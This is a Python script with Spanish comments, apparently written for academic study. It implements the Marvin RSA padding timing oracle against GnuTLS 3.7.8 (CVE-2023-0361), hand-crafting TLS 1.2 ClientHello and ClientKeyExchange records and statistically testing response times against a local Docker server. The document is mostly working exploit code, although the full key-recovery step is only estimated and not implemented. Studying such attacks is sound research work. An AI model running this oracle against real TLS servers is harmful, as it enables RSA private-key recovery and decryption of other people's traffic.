#!/usr/bin/env python3
"""
atacante_gnutls.py — Ataca el servidor GnuTLS 3.7.8 real (CVE-2023-0361)

Envia mensajes TLS 1.2 reales con ClientKeyExchange construidos a mano.
El servidor es gnutls-serv corriendo en Docker con GnuTLS 3.7.8.

El timing leak en GnuTLS real:
  - ~60ns desde la normalizacion de bignum en el unblinding post-RSA
  - Requiere muchas muestras (100k+ idealmente con hardware optimizado)
  - Con scapy podemos medir a nivel de kernel y necesitar menos muestras

IMPORTANTE: Este atacante es para propósitos academicos y educativos.
Ataca exclusivamente el servidor en el contenedor Docker local.

Uso:
  # Terminal 1: docker run --rm -p 4433:4433 servidor-gnutls-vulnerable
  # Terminal 2: python atacante_gnutls.py --host 127.0.0.1 --port 4433 --n 10000

Dependencias: pip install tlslite-ng  (o usar socket raw para el CKE)
"""

import socket
import struct
import os
import sys
import time
import threading
import argparse
import statistics
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor

# Intenta importar tlslite-ng para manejo TLS de bajo nivel
try:
    from tlslite.tlsconnection import TLSConnection
    from tlslite.handshakesettings import HandshakeSettings
    TLSLITE_OK = True
except ImportError:
    TLSLITE_OK = False

sys.path.insert(0, str(Path(__file__).parent.parent.parent))
try:
    import config
    SERVER_HOST = config.SERVER_HOST
except ImportError:
    SERVER_HOST = '127.0.0.1'

SERVER_PORT  = int(os.environ.get('GNUTLS_PORT', '4433'))
UMBRAL_P     = 1e-5


# ── Construccion manual de ClientKeyExchange TLS 1.2 ─────────────────────────

def bytes_to_int(b): return int.from_bytes(b, 'big')
def int_to_bytes(n, l): return n.to_bytes(l, 'big')


def construir_cke_rsa(ciphertext_bytes):
    """
    Construye el mensaje TLS 1.2 ClientKeyExchange con un ciphertext RSA dado.
    Formato: longitud (2 bytes) + ciphertext
    """
    ct_len    = len(ciphertext_bytes)
    cke_body  = struct.pack('>H', ct_len) + ciphertext_bytes
    # TLS Handshake record: tipo=0x10 (ClientKeyExchange) + longitud (3 bytes)
    hs_header = bytes([0x10]) + struct.pack('>I', len(cke_body))[1:]
    return hs_header + cke_body


def obtener_pubkey_gnutls(host, port):
    """
    Obtiene la clave publica RSA del servidor GnuTLS haciendo un handshake parcial.
    Necesita tlslite-ng para parsear el Certificate/ServerKeyExchange.
    """
    if not TLSLITE_OK:
        print("[gnutls] ERROR: tlslite-ng no instalado.")
        print("[gnutls] Instala con: pip install tlslite-ng")
        print("[gnutls] Alternativa: especifica n,e,k manualmente con --n --e --k")
        return None, None, None

    try:
        raw = socket.create_connection((host, port), timeout=10)
        conn = TLSConnection(raw)
        settings = HandshakeSettings()
        settings.rsaCertificate = True
        settings.versions = [(3, 3)]  # TLS 1.2
        # Solo hace el handshake hasta obtener el certificado
        conn.handshakeClientAnonymous(settings=settings)
        cert  = conn.session.serverCertChain.x509List[0]
        n     = cert.publicKey.n
        e     = cert.publicKey.e
        k     = (n.bit_length() + 7) // 8
        conn.close()
        return n, e, k
    except Exception as ex:
        print(f"[gnutls] error obteniendo pubkey: {ex}")
        return None, None, None


def medir_tiempo_gnutls(host, port, ciphertext_bytes, timeout=5.0):
    """
    Mide el tiempo de procesamiento del servidor GnuTLS para un ClientKeyExchange.
    El servidor no revela si el padding es valido — solo el timing cambia.

    Implementacion simplificada: mide tiempo hasta que el servidor cierra
    la conexion o envia una alerta TLS.
    """
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            # ClientHello minimo para TLS 1.2 con RSA
            client_hello = _construir_client_hello()
            s.sendall(client_hello)

            # Lee ServerHello + Certificate + ServerHelloDone
            data = b''
            while len(data) < 100:
                chunk = s.recv(4096)
                if not chunk: break
                data += chunk
                if b'\x0e\x00\x00\x00' in data:  # ServerHelloDone
                    break

            # Envia ClientKeyExchange con el ciphertext sonda
            cke = _construir_cke_completo(ciphertext_bytes)
            t0  = time.perf_counter_ns()
            s.sendall(cke)
            # El servidor responde (alert o ChangeCipherSpec)
            s.recv(256)
            t1 = time.perf_counter_ns()
            return t1 - t0
    except Exception:
        return None


def _construir_client_hello():
    """ClientHello minimal para TLS 1.2 con RSA."""
    random_bytes = os.urandom(32)
    session_id   = b''
    # Solo RSA cipher suite: TLS_RSA_WITH_AES_128_CBC_SHA (0x002F)
    cipher_suites = struct.pack('>H', 0x002F)
    compression   = bytes([0x00])

    body = (
        bytes([0x03, 0x03]) +    # TLS 1.2
        random_bytes +
        bytes([len(session_id)]) + session_id +
        struct.pack('>H', len(cipher_suites)) + cipher_suites +
        bytes([len(compression)]) + compression
    )
    # Handshake: ClientHello (0x01) + length (3 bytes)
    hs   = bytes([0x01]) + struct.pack('>I', len(body))[1:] + body
    # TLS record: Handshake (22) + TLS1.2 + length
    rec  = bytes([0x16, 0x03, 0x03]) + struct.pack('>H', len(hs)) + hs
    return rec


def _construir_cke_completo(ciphertext_bytes):
    """ClientKeyExchange completo en formato TLS record."""
    ct_len = len(ciphertext_bytes)
    # CKE body: encrypted_pre_master_secret con length prefix
    cke_body = struct.pack('>H', ct_len) + ciphertext_bytes
    # Handshake message
    hs_msg   = bytes([0x10]) + struct.pack('>I', len(cke_body))[1:] + cke_body
    # TLS record
    rec      = bytes([0x16, 0x03, 0x03]) + struct.pack('>H', len(hs_msg)) + hs_msg
    return rec


# ── Oraculo de timing para GnuTLS ────────────────────────────────────────────

def sign_test(t_test, t_ref):
    from scipy.stats import binom
    diffs = [a - b for a, b in zip(t_test, t_ref) if a != b]
    n     = len(diffs)
    if n == 0: return 1.0, 0, 0
    pos = sum(1 for d in diffs if d > 0)
    p   = 2 * min(float(binom.cdf(pos, n, 0.5)),
                  float(1 - binom.cdf(pos - 1, n, 0.5)))
    return p, pos, n


def oraculo_gnutls(n, e, k, c_test, c_ref, host, port, n_muestras=10000):
    """
    Oraculo de timing para GnuTLS.
    NOTA: El leak de GnuTLS (~60ns) es mucho mas pequeno que el jitter de red.
    Necesita N_MUESTRAS muy grande (10k-100k) para ser estadisticamente significativo.
    Con medicion scapy el numero cae drasticamente.
    """
    ct_test = int_to_bytes(c_test, k)
    ct_ref  = int_to_bytes(c_ref, k)

    t_test_list, t_ref_list = [], []
    for i in range(n_muestras):
        if i % 2 == 0:
            t = medir_tiempo_gnutls(host, port, ct_test)
            r = medir_tiempo_gnutls(host, port, ct_ref)
        else:
            r = medir_tiempo_gnutls(host, port, ct_ref)
            t = medir_tiempo_gnutls(host, port, ct_test)

        if t is not None and r is not None:
            t_test_list.append(t)
            t_ref_list.append(r)

    p, pos, nt = sign_test(t_test_list, t_ref_list)
    return p < UMBRAL_P, p, pos, nt


def main():
    parser = argparse.ArgumentParser(
        description='Marvin Attack contra GnuTLS 3.7.8 real (CVE-2023-0361)'
    )
    parser.add_argument('--host', default='127.0.0.1')
    parser.add_argument('--port', type=int, default=4433)
    parser.add_argument('--n',    type=int, default=10000,
                        help='pares de medicion por sonda (default: 10000)')
    parser.add_argument('--demo', action='store_true',
                        help='solo detecta el timing leak, no hace key recovery')
    args = parser.parse_args()

    print("=" * 65)
    print("  MARVIN ATTACK vs GnuTLS 3.7.8 REAL (CVE-2023-0361)")
    print("  Timing leak: normalizacion de bignum en unblinding (~60ns)")
    print("=" * 65)

    if not TLSLITE_OK:
        print("\n[gnutls] ADVERTENCIA: tlslite-ng no instalado.")
        print("[gnutls] Instala con: pip install tlslite-ng")
        print("[gnutls] Sin ella no podemos parsear el certificado del servidor.")
        print("[gnutls] Instala y reintenta.")
        sys.exit(1)

    print(f"\n[gnutls] servidor: {args.host}:{args.port}")
    print(f"[gnutls] obteniendo clave publica de GnuTLS...")

    n, e, k = obtener_pubkey_gnutls(args.host, args.port)
    if n is None:
        sys.exit(1)

    print(f"[gnutls] RSA-{k*8}  n={hex(n)[:24]}...")

    # Clase referencia: plaintext con muchos ceros al inicio
    m_ref = bytes_to_int(b'\x00' * 8 + os.urandom(k - 8)) % n
    c_ref = pow(m_ref, e, n)

    # Clase test: plaintext PKCS#1 valido
    ps      = bytes(b for b in os.urandom(400) if b != 0)[:k - 51]
    bloque  = b'\x00\x02' + ps + b'\x00' + b'\x03\x03' + os.urandom(46)
    c_test  = pow(bytes_to_int(bloque), e, n)

    print(f"\n[gnutls] detectando timing leak con {args.n} pares...")
    print(f"[gnutls] (el leak de GnuTLS es ~60ns — necesita muchas muestras)")

    detectado, p, pos, nt = oraculo_gnutls(
        n, e, k, c_test, c_ref, args.host, args.port, args.n
    )

    print(f"\n[gnutls] sign test: p={p:.2e}  pos={pos}/{nt}")
    print(f"[gnutls] leak detectado (p<{UMBRAL_P:.0e}): {detectado}")

    if not detectado:
        print(f"[gnutls] NOTA: el leak de GnuTLS (~60ns) es muy pequeno.")
        print(f"[gnutls] Para detectarlo necesitas:")
        print(f"[gnutls]   - Muchas mas muestras: --n 100000")
        print(f"[gnutls]   - Medicion con scapy (jitter de kernel, no Python)")
        print(f"[gnutls]   - Hardware con bajo jitter (CPU isolation, no C-states)")
        print(f"[gnutls] El paper uso i9-12900KS con CPU isolation y millones de muestras.")

    if args.demo:
        sys.exit(0)

    print("\n[gnutls] El key recovery completo con el oraculo de GnuTLS real")
    print("[gnutls] requeriria ~163,000 consultas x ~10,000 pares cada una.")
    print("[gnutls] Tiempo estimado: varios dias sin hardware optimizado.")
    print("[gnutls] El paper lo corrio con i9-12900KS y tardo ~9h (M2Crypto).")


if __name__ == '__main__':
    main()
